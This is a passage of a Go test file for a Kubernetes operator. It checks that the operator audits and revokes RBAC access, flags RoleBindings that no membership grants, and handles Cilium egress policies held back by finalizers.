		Expect(again).To(ContainElement(HaveField("Details", And(HaveKeyWithValue("changed", "true"), HaveKeyWithValue("found", ContainSubstring(`"egress":[{}]`))))))
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(link), link)).To(Succeed())
		Expect(link.Spec.Egress).To(BeEmpty())
		letGo(link)
		settle(app)
		Expect(said()).To(BeEmpty())
	})

	It("don't let a membership end in the log while a RoleBinding of it is left", func() {
		app := newApp()
		settle(app)
		memberships := &ChoDomainMembershipReconciler{Client: c, AuditLogger: log}
		production := app.Name + "-pay"
		// In a cluster the controller manager fills this one, and here is none.
		view := &rbacv1.ClusterRole{}
		Expect(k8sClient.Get(ctx, client.ObjectKey{Name: "view"}, view)).To(Succeed())
		before := view.Rules
		allow := func(rules []rbacv1.PolicyRule) {
			view.Rules = rules
			Expect(k8sClient.Update(ctx, view)).To(Succeed())
		}
		allow([]rbacv1.PolicyRule{{APIGroups: []string{""}, Resources: []string{"pods"}, Verbs: []string{"list"}}})
		DeferCleanup(func() { allow(before) })
		for how, end := range map[string]func(m *choristerv1alpha1.ChoDomainMembership){
			"MembershipRemoved": func(m *choristerv1alpha1.ChoDomainMembership) { Expect(k8sClient.Delete(ctx, m)).To(Succeed()) },
			"MembershipExpired": func(*choristerv1alpha1.ChoDomainMembership) {
				memberships.now = func() time.Time { return time.Now().Add(2 * time.Hour) }
			},
		} {
			By("ending one: " + how)
			memberships.now = nil
			member := &choristerv1alpha1.ChoDomainMembership{ObjectMeta: metav1.ObjectMeta{Name: app.Name + "-" + strings.ToLower(how), Namespace: "default"},
				Spec: choristerv1alpha1.ChoDomainMembershipSpec{Application: app.Name, Domain: "pay", Identity: "bo@example.com", Role: "developer",
					ExpiresAt: &metav1.Time{Time: time.Now().Add(time.Hour)}}}
			Expect(k8sClient.Create(ctx, member)).To(Succeed())
			look := func() (reconcile.Result, error) {
				return memberships.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(member)})
			}
			_, err := look()
			Expect(err).NotTo(HaveOccurred())
			held := &rbacv1.RoleBinding{}
			Expect(k8sClient.Get(ctx, client.ObjectKey{Namespace: production, Name: "membership-" + member.Name + "-prod"}, held)).To(Succeed())
			held.Finalizers = []string{"mine.example.com/keep"}
			// Under the name of chorister's program and in another second, this would be a change of what chorister wrote.
			Expect(k8sClient.Update(ctx, held, client.FieldOwner("kubectl-edit"))).To(Succeed())
			log.Events = nil
			mayRead := func() bool {
				review := &authorizationv1.SubjectAccessReview{Spec: authorizationv1.SubjectAccessReviewSpec{User: "bo@example.com",
					ResourceAttributes: &authorizationv1.ResourceAttributes{Namespace: production, Verb: "list", Resource: "pods"}}}
				ExpectWithOffset(1, k8sClient.Create(ctx, review)).To(Succeed())
				return review.Status.Allowed
			}
			Eventually(mayRead).Should(BeTrue())

			webhook = putsBack(held)
			heldAfter = time.Minute
			DeferCleanup(func() { heldAfter = time.Minute })
			end(member)
			for range 2 {
				again, err := look()
				Expect(err).NotTo(HaveOccurred())
				Expect(again.RequeueAfter).To(And(BeNumerically(">", 0), BeNumerically("<=", time.Minute)), "nothing wakes chorister when it is gone")
			}
			Expect(log.GetEvents()).To(BeEmpty(), "a deletion takes a moment")
			heldAfter = 0
			for range 3 {
				_, err = look()
				Expect(err).NotTo(HaveOccurred())
			}
			events := log.GetEvents()
			Expect(events).To(HaveLen(1))
			Expect(events[0].Action).To(Equal("RemovalHeld"))
			Expect(events[0].Actor).To(Equal(auditActorController), "nobody is accused")
			Expect(events[0].Details).To(HaveKeyWithValue("held", "RoleBinding "+production+"/"+held.Name+" (chorister deleted it, but it is still there and counts, because of the finalizer mine.example.com/keep)"))
			Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(member), member)).To(Succeed())
			ready := meta.FindStatusCondition(member.Status.Conditions, "Ready")
			Expect(ready.Status).To(Equal(metav1.ConditionFalse))
			Expect(ready.Reason).To(Equal("RemovalHeld"))
			settle(app)
			Expect(said()).To(BeEmpty(), "the membership says it, and it is still there")
			Expect(mayRead()).To(BeTrue(), "the RoleBinding still counts for Kubernetes")

			By("taking the access out of the RoleBinding that somebody else keeps")
			webhook = nil
			for range 2 {
				_, err = look()
				Expect(err).NotTo(HaveOccurred())
			}
			events = log.GetEvents()
			Expect(events).To(HaveLen(2))
			Expect(events[0].Details).To(HaveKeyWithValue("held", "RoleBinding "+production+"/"+held.Name+" (chorister deleted it, but it is still there, because of the finalizer mine.example.com/keep. It gives nobody any rights any more)"))
			Expect([]string{events[0].Action, events[1].Action}).To(Equal([]string{"HeldObjectEmptied", how}))
			Eventually(mayRead).Should(BeFalse())
			Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(held), held)).To(Succeed())
			Expect(held.Subjects).To(BeEmpty())
			Expect(held.Finalizers).To(Equal([]string{"mine.example.com/keep"}), "that belongs to somebody else")
			settle(app)
			said()
			Expect(meta.IsStatusConditionTrue(app.Status.Conditions, onlyMemberships.condition)).To(BeTrue())

			By("naming who gets rights from it again")
			held.Subjects = []rbacv1.Subject{{Kind: rbacv1.UserKind, APIGroup: rbacv1.GroupName, Name: "eve@example.com"}}
			Expect(k8sClient.Update(ctx, held)).To(Succeed())
			settle(app)
			Expect(said()).To(Equal([]string{"pay: ForeignRoleBindingFound RoleBinding " + production + "/" + held.Name}))

			if how == "MembershipExpired" {
				By("giving access through it again when the membership goes on")
				_, err = look()
				Expect(err).NotTo(HaveOccurred())
				settle(app)
				Expect(said()).To(ContainElement(HavePrefix("pay: HeldObjectEmptied")))
				Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(member), member)).To(Succeed())
				member.Spec.ExpiresAt = &metav1.Time{Time: time.Now().Add(3 * time.Hour)}
				Expect(k8sClient.Update(ctx, member)).To(Succeed())
				_, err = look()
				Expect(err).NotTo(HaveOccurred())
				Eventually(mayRead).Should(BeTrue())
				Expect(k8sClient.Delete(ctx, member)).To(Succeed())
				log.Events = nil
				_, err = look()
				Expect(err).NotTo(HaveOccurred())
				Eventually(mayRead).Should(BeFalse())
				Expect(log.GetEvents()).To(ContainElement(And(HaveField("Action", actionEmptied), HaveField("Details", Not(HaveKey("changed"))))), "chorister filled it itself")
			}
			Expect(k8sClient.Patch(ctx, held, client.RawPatch(types.MergePatchType, []byte(`{"metadata":{"finalizers":null}}`)))).To(Succeed())
			settle(app)
			said()
		}
	})

	It("don't leave rights in a sandbox to the owner before when a finalizer keeps their RoleBinding", func() {
		app := newApp()
		settle(app)
		sandbox := newSandbox(app.Name)
		settle(sandbox)
		member := &choristerv1alpha1.ChoDomainMembership{ObjectMeta: metav1.ObjectMeta{Name: app.Name + "-a", Namespace: "default"},
			Spec: choristerv1alpha1.ChoDomainMembershipSpec{Application: app.Name, Domain: "pay", Identity: "a@example.com", Role: "developer"}}
		Expect(k8sClient.Create(ctx, member)).To(Succeed())
		memberships := &ChoDomainMembershipReconciler{Client: c, AuditLogger: log}
		look := func() {
			_, err := memberships.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(member)})
			ExpectWithOffset(1, err).NotTo(HaveOccurred())
		}
		look()
		given := &rbacv1.RoleBinding{}
		Expect(k8sClient.Get(ctx, client.ObjectKey{Namespace: sandbox.Status.Namespace, Name: "membership-" + member.Name}, given)).To(Succeed())
		given.Finalizers = []string{"mine.example.com/keep"}
		Expect(k8sClient.Update(ctx, given)).To(Succeed())
		said()
		sandbox.Spec.Owner = "new-owner@example.com"
		Expect(k8sClient.Update(ctx, sandbox)).To(Succeed())
		settle(sandbox)
		Expect(said()).To(ConsistOf(HavePrefix("pay: HeldObjectEmptied RoleBinding " + sandbox.Status.Namespace + "/" + given.Name)))
		Expect(meta.IsStatusConditionTrue(sandbox.Status.Conditions, onlyMemberships.condition)).To(BeTrue())
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(given), given)).To(Succeed())
		Expect(given.Subjects).To(BeEmpty())
		look()
		settle(sandbox)
		Expect(said()).To(BeEmpty(), "it is on record")
		given.Finalizers = nil
		Expect(k8sClient.Update(ctx, given)).To(Succeed())
		Expect(k8sClient.Delete(ctx, member)).To(Succeed())
		look()
	})

	It("don't hide what else went wrong behind something that is still there", func() {
		held := &heldError{}
		Expect(withoutHeld(goerrors.Join(nil, goerrors.Join(held, nil)))).To(Succeed())
		Expect(withoutHeld(goerrors.Join(held, goerrors.Join(goerrors.New("no answer"), held)))).To(MatchError("no answer"))
	})

	It("don't let a path end in the log while the rule that opens it is left", func() {
		app := newApp()
		settle(app)
		network := newNetwork(app.Name)
		settle(network)
		policy := cilium("CiliumNetworkPolicy", network.Namespace, "out-egress")
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(policy), policy)).To(Succeed())
		policy.SetFinalizers([]string{"mine.example.com/keep"})
		Expect(k8sClient.Update(ctx, policy)).To(Succeed())
		settle(network)
		log.Events = nil
		network.Spec.Egress = nil
		Expect(k8sClient.Update(ctx, network)).To(Succeed())
		webhook = putsBack(policy)
		look := func() []string {
			for range 2 {
				Expect(client.IgnoreNotFound(func() error {
					r := &ChoNetworkReconciler{Client: everythingPromoted{SavesStatus(c)}, Scheme: c.Scheme(), AuditLogger: log}
					_, err := r.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(network)})
					return err
				}())).To(Succeed())
			}
			out := make([]string, 0, 1)
			for _, e := range log.GetEvents() {
				out = append(out, strings.TrimSpace(e.Action+" "+e.Details["closed"]))
			}
			log.Events = nil
			return out
		}
		Expect(look()).To(BeEmpty())
		heldAfter = 0
		DeferCleanup(func() { heldAfter = time.Minute })
		Expect(look()).To(Equal([]string{"RemovalHeld"}))
		Expect(look()).To(BeEmpty())
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(network), network)).To(Succeed())
		Expect(meta.FindStatusCondition(network.Status.Conditions, "Ready").Message).To(ContainSubstring("out-egress (chorister deleted it, but it is still there"))
		Expect(k8sClient.Delete(ctx, network)).To(Succeed())
		Expect(look()).To(BeEmpty())
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(network), network)).To(Succeed(), "it stays until the path is closed")

		By("emptying the rule, which closes the path as well")
		webhook = nil
		Expect(look()).To(ConsistOf("HeldObjectEmptied", "NetworkChanged", And(HavePrefix("NetworkDeleted "), ContainSubstring("api.example.com"))))
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(policy), policy)).To(Succeed())
		Expect(policy.Object["spec"]).To(And(HaveKeyWithValue("egress", []any{map[string]any{}}), HaveKey("endpointSelector")))
		settle(app)
		Expect(said()).To(BeEmpty(), "it is on record, and opens nothing")
		Expect(isolated(app.Status.Conditions).Status).To(Equal(metav1.ConditionTrue))
		Expect(k8sClient.Patch(ctx, policy, client.RawPatch(types.MergePatchType, []byte(`{"metadata":{"finalizers":null}}`)))).To(Succeed())
	})

	It("give rights from when somebody wrote who has them, and not from when the RoleBinding was made", func() {
		app := newApp()
		settle(app)
		namespace := app.Name + "-pay"
		eve := []rbacv1.Subject{{Kind: rbacv1.UserKind, APIGroup: rbacv1.GroupName, Name: "eve@example.com"}}
		binding := func(name, role string, subjects []rbacv1.Subject, by string) *rbacv1.RoleBinding {
			b := &rbacv1.RoleBinding{ObjectMeta: metav1.ObjectMeta{Namespace: namespace, Name: name}, Subjects: subjects,
				RoleRef: rbacv1.RoleRef{APIGroup: rbacv1.GroupName, Kind: "ClusterRole", Name: "admin"}}
			if role != "" {
				b.RoleRef.Kind, b.RoleRef.Name = "Role", role
			}
			Expect(k8sClient.Create(ctx, b, client.FieldOwner(by))).To(Succeed())
			return b
		}
		empty, labelled := binding("empty", "", nil, "kubectl-create"), binding("labelled", "", eve, "kubectl-create")
		binding("roleless", "later", eve, "kubectl-create")
		unnoted := binding("unnoted", "", eve, "kubectl-create")
		left := binding("left", "", eve, ourName())
		made := empty.CreationTimestamp.UTC().Format(time.RFC3339)

		time.Sleep(2100 * time.Millisecond) // The API server says to the second when somebody wrote.
		empty.Subjects = eve
		Expect(k8sClient.Update(ctx, empty, client.FieldOwner("kubectl-edit"))).To(Succeed())
		added := lastWrite(empty).Time.UTC().Format(time.RFC3339)
		Expect(added > made).To(BeTrue())
		labelled.Labels = map[string]string{"team": "red"}
		Expect(k8sClient.Update(ctx, labelled, client.FieldOwner("kubectl-label"))).To(Succeed())
		role := &rbacv1.Role{ObjectMeta: metav1.ObjectMeta{Namespace: namespace, Name: "later"}, Rules: []rbacv1.PolicyRule{{APIGroups: []string{""}, Resources: []string{"secrets"}, Verbs: []string{"get"}}}}
		Expect(k8sClient.Create(ctx, role, client.FieldOwner("kubectl-create"))).To(Succeed())
		unnoted.ManagedFields = []metav1.ManagedFieldsEntry{{}}
		Expect(k8sClient.Update(ctx, unnoted)).To(Succeed())

		log.Events = nil
		settle(app)
		says := map[string]map[string]string{}
		for _, e := range log.GetEvents() {
			Expect(e.Action).To(Equal("ForeignRoleBindingFound"))
			says[strings.TrimPrefix(e.Details["binding"], "RoleBinding "+namespace+"/")] = e.Details
		}
		Expect(says).To(HaveLen(5))
		Expect(says["empty"]).To(And(HaveKeyWithValue("from", added), HaveKeyWithValue("made", made)), "eve got them later")
		Expect(says["labelled"]).To(And(HaveKeyWithValue("from", labelled.CreationTimestamp.UTC().Format(time.RFC3339)), Not(HaveKey("made"))), "a label gives nobody anything")
		Expect(says["roleless"]).To(And(HaveKeyWithValue("from", role.CreationTimestamp.UTC().Format(time.RFC3339)), HaveKey("made")), "without the role it gave nothing")
		for name, b := range map[string]*rbacv1.RoleBinding{"unnoted": unnoted, "left": left} {
			Expect(says[name]).To(And(Not(HaveKey("from")), HaveKeyWithValue("made", b.CreationTimestamp.UTC().Format(time.RFC3339))), "nobody knows since when, for "+name)
		}

		By("not giving a time for what a Role that is gone took away")
		Expect(k8sClient.Delete(ctx, role)).To(Succeed())
		log.Events = nil
		settle(app)
		Expect(log.GetEvents()).To(HaveLen(1))
		Expect(log.GetEvents()[0].Details).To(And(HaveKeyWithValue("changed", "true"), Not(HaveKey("from")), HaveKeyWithValue("found", ContainSubstring("there is no such role"))))
	})

	It("show when somebody has rights that no membership gives", func() {
		app := newApp()
		settle(app)
		sandbox := newSandbox(app.Name)
		settle(sandbox)
		member := &choristerv1alpha1.ChoDomainMembership{ObjectMeta: metav1.ObjectMeta{Name: app.Name + "-a", Namespace: "default"},
			Spec: choristerv1alpha1.ChoDomainMembershipSpec{Application: app.Name, Domain: "pay", Identity: "a@example.com", Role: "developer"}}
		Expect(k8sClient.Create(ctx, member)).To(Succeed())
		memberships := &ChoDomainMembershipReconciler{Client: c, Scheme: c.Scheme(), AuditLogger: log}
		_, err := memberships.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(member)})
		Expect(err).NotTo(HaveOccurred())
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(member), member)).To(Succeed())
		DeferCleanup(func() {
			Expect(k8sClient.Delete(ctx, member)).To(Succeed())
			_, err := memberships.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(member)})
			Expect(err).NotTo(HaveOccurred())
		})
		production, own := app.Name+"-pay", app.Name+"-pay-sandbox-al"
		database := &unstructured.Unstructured{Object: map[string]any{"metadata": map[string]any{"namespace": own, "name": "pay-main", "uid": "of-the-database"}}}
		database.SetGroupVersionKind(sgClusterGVK)
		databases = append(databases, database)
		account := func(namespace string) rbacv1.Subject {
			return rbacv1.Subject{Kind: rbacv1.ServiceAccountKind, Namespace: namespace, Name: "pay-main-patroni"}
		}
		patroni := &rbacv1.RoleBinding{ObjectMeta: metav1.ObjectMeta{Namespace: own, Name: "pay-main-patroni",
			OwnerReferences: []metav1.OwnerReference{*metav1.NewControllerRef(database, sgClusterGVK)}},
			RoleRef: rbacv1.RoleRef{APIGroup: rbacv1.GroupName, Kind: "Role", Name: "pay-main-patroni"}, Subjects: []rbacv1.Subject{account(own)}}
		Expect(k8sClient.Create(ctx, patroni)).To(Succeed())
		check := func(obj client.Object, bindings ...string) {
			settle(obj)
			var conditions []metav1.Condition
			var domain string
			switch o := obj.(type) {
			case *choristerv1alpha1.ChoApplication:
				conditions, domain = o.Status.Conditions, "pay"
			case *choristerv1alpha1.ChoSandbox:
				conditions, domain = o.Status.Conditions, "pay"
			}
			condition := meta.FindStatusCondition(conditions, "RightsFromMemberships")
			ExpectWithOffset(1, condition).NotTo(BeNil())
			events := make([]string, 0, len(bindings))
			for _, name := range bindings {
				ExpectWithOffset(1, condition.Message).To(ContainSubstring(name))
				events = append(events, domain+": ForeignRoleBindingFound RoleBinding "+name)
			}
			want := metav1.ConditionTrue
			if len(bindings) > 0 {
				want = metav1.ConditionFalse
			}
			ExpectWithOffset(1, condition.Status).To(Equal(want), condition.Message)
			ExpectWithOffset(1, said()).To(ConsistOf(events))
		}
		check(app)
		check(sandbox)

		By("accusing nobody while the cache is behind, or while a membership ends")
		behind = true
		check(app)
		ending = &rbacv1.RoleBinding{ObjectMeta: metav1.ObjectMeta{Namespace: production, Name: "membership-" + member.Name + "-prod"}}
		check(app)
		behind, ending = false, nil
		_, err = memberships.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(member)})
		Expect(err).NotTo(HaveOccurred())

		By("accusing nobody while a role changes, or when a sandbox gets another owner")
		check(sandbox) // The membership has its binding there by now.
		role := func(role string) {
			Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(member), member)).To(Succeed())
			member.Spec.Role = role
			Expect(k8sClient.Update(ctx, member)).To(Succeed())
			check(app)
			check(sandbox)
			_, err = memberships.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(member)})
			Expect(err).NotTo(HaveOccurred())
			check(sandbox)
		}
		role("viewer")
		role("developer")
		given := &rbacv1.RoleBinding{}
		inSandbox := client.ObjectKey{Namespace: own, Name: "membership-" + member.Name}
		Expect(k8sClient.Get(ctx, inSandbox, given)).To(Succeed())
		sandbox.Spec.Owner = "new-owner@example.com"
		Expect(k8sClient.Update(ctx, sandbox)).To(Succeed())
		check(sandbox)
		Expect(apierrors.IsNotFound(k8sClient.Get(ctx, inSandbox, given))).To(BeTrue(), "the old owner has no rights there any more")
		given.ObjectMeta = metav1.ObjectMeta{Namespace: own, Name: given.Name, Labels: given.Labels}
		Expect(k8sClient.Create(ctx, given)).To(Succeed()) // by somebody, now that the change is on record
		check(sandbox, own+"/"+given.Name)
		_, err = memberships.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(member)})
		Expect(err).NotTo(HaveOccurred())
		settle(sandbox)
		Expect(said()).To(Equal([]string{"pay: ForeignRoleBindingGone RoleBinding " + own + "/" + given.Name}))

		By("finding what somebody made while the rules were off")
		bindings := &rbacv1.RoleBindingList{}
		Expect(k8sClient.List(ctx, bindings, client.InNamespace(production))).To(Succeed())
		Expect(bindings.Items).To(HaveLen(1))
		copied := bindings.Items[0] // The labels of the membership, but more than it gives.
		copied.ObjectMeta = metav1.ObjectMeta{Namespace: production, Name: "copied", Labels: copied.Labels}
		copied.RoleRef.Name = "admin"
		Expect(k8sClient.Create(ctx, &copied)).To(Succeed())
		check(app, production+"/copied")
		persist := &rbacv1.RoleBinding{ObjectMeta: metav1.ObjectMeta{Namespace: own, Name: "persist"},
			RoleRef: rbacv1.RoleRef{APIGroup: rbacv1.GroupName, Kind: "ClusterRole", Name: "admin"}, Subjects: []rbacv1.Subject{account(own)}}
		Expect(k8sClient.Create(ctx, persist)).To(Succeed())
		check(sandbox, own+"/persist")
		persist.Subjects = append(persist.Subjects, rbacv1.Subject{Kind: rbacv1.UserKind, APIGroup: rbacv1.GroupName, Name: "eve@example.com"})
		Expect(k8sClient.Update(ctx, persist)).To(Succeed())
		check(sandbox, own+"/persist")
		Expect(k8sClient.Delete(ctx, persist)).To(Succeed())
		settle(sandbox)
		Expect(said()).To(Equal([]string{"pay: ForeignRoleBindingGone RoleBinding " + own + "/persist"}))

		By("naming a binding again when somebody changes or deletes the Role that it is for")
		reads := &rbacv1.Role{ObjectMeta: metav1.ObjectMeta{Namespace: own, Name: "reads"}, Rules: []rbacv1.PolicyRule{{APIGroups: []string{""}, Resources: []string{"pods"}, Verbs: []string{"get"}}}}
		Expect(k8sClient.Create(ctx, reads, client.FieldOwner("maker"))).To(Succeed())
		reader := &rbacv1.RoleBinding{ObjectMeta: metav1.ObjectMeta{Namespace: own, Name: "reader"},
			RoleRef: rbacv1.RoleRef{APIGroup: rbacv1.GroupName, Kind: "Role", Name: "reads"}, Subjects: []rbacv1.Subject{{Kind: rbacv1.UserKind, APIGroup: rbacv1.GroupName, Name: "eve@example.com"}}}
		Expect(k8sClient.Create(ctx, reader, client.FieldOwner("maker"))).To(Succeed())
		check(sandbox, own+"/reader")
		settle(sandbox)
		Expect(said()).To(BeEmpty(), "nothing has changed")
		again := func(details OmegaMatcher) {
			GinkgoHelper()
			settle(sandbox)
			events := log.GetEvents()
			Expect(events).To(HaveLen(1))
			Expect(events[0].Details).To(And(HaveKeyWithValue("changed", "true"), details))
			Expect(said()).To(Equal([]string{"pay: ForeignRoleBindingFound RoleBinding " + own + "/reader"}))
		}
		time.Sleep(1100 * time.Millisecond) // The API server says to the second when somebody wrote.
		reads.Rules[0].Resources = []string{"secrets"}
		Expect(k8sClient.Update(ctx, reads, client.FieldOwner("widener"))).To(Succeed())
		written := lastWrite(reads).Time.UTC().Format(time.RFC3339)
		again(And(HaveKeyWithValue("found", ContainSubstring(`"resources":["secrets"]`)), HaveKeyWithValue("from", written), HaveKeyWithValue("client", "widener at "+written)))
		Expect(k8sClient.Delete(ctx, reads)).To(Succeed())
		again(HaveKeyWithValue("found", ContainSubstring("there is no such role")))
		Expect(k8sClient.Delete(ctx, reader)).To(Succeed())
		settle(sandbox)
		Expect(said()).To(Equal([]string{"pay: ForeignRoleBindingGone RoleBinding " + own + "/reader"}))

		By("not believing a binding that only claims to be for a database")
		posing := patroni.DeepCopy()
		posing.ObjectMeta = metav1.ObjectMeta{Namespace: own, Name: "posing", OwnerReferences: patroni.OwnerReferences}
		posing.OwnerReferences[0].UID = "another"
		Expect(k8sClient.Create(ctx, posing)).To(Succeed())
		check(sandbox, own+"/posing")
	})
})

// waitingDatabase makes a database in a domain of app, with a volume and without a backup.
func waitingDatabase(app *choristerv1alpha1.ChoApplication, domain string) {
	GinkgoHelper()
	namespace := app.Name + "-" + domain
	for _, o := range []client.Object{
		&choristerv1alpha1.ChoDatabase{ObjectMeta: metav1.ObjectMeta{Name: "main", Namespace: namespace},
			Spec: choristerv1alpha1.ChoDatabaseSpec{Application: app.Name, Domain: domain, Engine: "postgres"}},
		&corev1.PersistentVolumeClaim{ObjectMeta: metav1.ObjectMeta{Namespace: namespace, Name: domain + "-main-data-" + domain + "-main-0", Labels: map[string]string{"stackgres.io/cluster-name": domain + "-main"}},
			Spec: corev1.PersistentVolumeClaimSpec{AccessModes: []corev1.PersistentVolumeAccessMode{corev1.ReadWriteOnce},
				Resources: corev1.VolumeResourceRequirements{Requests: corev1.ResourceList{corev1.ResourceStorage: resource.MustParse("1Gi")}}}},
	} {
		Expect(k8sClient.Create(ctx, o)).To(Succeed())
	}
}

// Another rule can get the name of one that chorister was about to change when its namespace went. It must not look as if somebody had changed it.
func TestEmptiedEntryIsOfOneRule(t *testing.T) {
	app := &choristerv1alpha1.ChoApplication{ObjectMeta: metav1.ObjectMeta{UID: "emptied-entries"}}
	written := networkRulesOf(app).Written
	other := toUnstructured(&networkingv1.NetworkPolicy{ObjectMeta: metav1.ObjectMeta{Name: "a", UID: "new"}})
	isOther := func(key string) bool { return isAsSeen(app.UID, key, "", other) }

	for _, key := range []string{"one", "two", "three"} {
		written[key] = "declared/5.a.b"
	}
	emptyEntry(app, "one")
	emptyEntry(app, "two")
	if written["one"] != "" || isOther("one") || isOther("two") {
		t.Fatal("chorister would overwrite what somebody changed")
	}
	_ = writeOwn(app.UID, "three", func() error { return nil })
	if emptyEntry(app, "three"); !isOther("three") {
		t.Error("what chorister wrote itself looks like a change by somebody")
	}
	delete(written, "one")
	emptyEntry(app, "one")
	if !isOther("one") {
		t.Error("a new rule is compared with an old one of its name")
	}
	delete(written, "two")
	(&ruleKeeper{obj: app}).settledEntries()()
	if !isOther("two") {
		t.Error("a rule that is off the record is still compared")
	}
}
